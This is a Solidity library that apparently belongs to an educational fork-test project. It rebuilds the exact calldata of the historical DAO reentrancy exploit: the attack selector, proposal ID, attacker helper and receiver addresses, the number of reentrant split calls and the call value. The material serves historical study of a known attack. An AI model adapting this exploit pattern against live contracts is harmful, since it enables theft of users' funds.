// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

/* Readable reconstruction of the public exploit entry point used by the
historical DAO attacker helper contracts at:
- 0xC0ee9dB1a9E07cA63E4fF0d5FB6F86Bf68D47b89
- 0xF835A0247b0063C04EF22006eBe57c5F11977Cc4

The original Solidity source is not verified on Etherscan. This file does
not claim to be the exact original source. It exists to make the real
calldata readable for learners while the test still executes the attack
through the real deployed historical attacker contract on the fork.
*/
library HistoricalDaoAttackHelperReadable {
    // Selector extracted from the exploit transaction input:
    // 0x0ec3f2488a93839524add10ea229e773f6bc891b4eb4794c3337d4495263790b
    bytes4 internal constant EXECUTE_ATTACK_SELECTOR = 0xc4463c80;

    uint256 internal constant PROPOSAL_ID = 59;
    address internal constant MALICIOUS_NEW_CURATOR = 0xB656b2a9c3b2416437A811e07466cA712F5a5b5a;
    address internal constant TWIN_ATTACK_HELPER = 0xF835A0247b0063C04EF22006eBe57c5F11977Cc4;
    uint256 internal constant REENTRANT_SPLIT_CALLS = 9;
    address internal constant PAYOUT_RECEIVER = 0xF35e2cC8E6523d683eD44870f5B7cC785051a77D;

    uint256 internal constant ATTACK_CALL_VALUE = 137_624_510_999_999_990_000;

    /// @notice Builds the exact calldata used by the exploit transaction.
    /// @dev Parameter roles are inferred from the historical transaction,
    /// bytecode decompilation, and DAO split semantics.
    function exploitCalldata() internal pure returns (bytes memory) {
        return abi.encodeWithSelector(
            EXECUTE_ATTACK_SELECTOR,
            PROPOSAL_ID,
            MALICIOUS_NEW_CURATOR,
            TWIN_ATTACK_HELPER,
            REENTRANT_SPLIT_CALLS,
            PAYOUT_RECEIVER
        );
    }
}
